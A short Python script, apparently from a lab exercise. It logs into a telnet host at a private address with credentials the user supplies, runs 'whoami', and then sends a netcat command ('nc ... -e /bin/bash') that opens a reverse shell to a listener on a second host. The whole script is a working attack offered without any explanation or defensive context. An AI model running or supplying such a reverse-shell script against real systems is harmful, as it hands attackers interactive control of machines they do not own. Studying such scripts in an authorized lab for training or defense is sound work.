import getpass
import telnetlib

# initiate the target object
target = "192.168.56.104"
username = input("Enter your telnet username: ")
passwd = getpass.getpass("Enter your telnet password: ")

# bin to the target object
tn = telnetlib.Telnet(target)

tn.read_until(b"login: ")

tn.write(username.encode("ascii") + b"\n")

if passwd:
    tn.read_until(b"Password: ")
    tn.write(passwd.encode("ascii") + b"\n")

tn.write(b"whoami \n")
tn.write(b"nc 192.168.56.1 4444 -e /bin/bash \n")


print(tn.read_all().decode("ascii"))
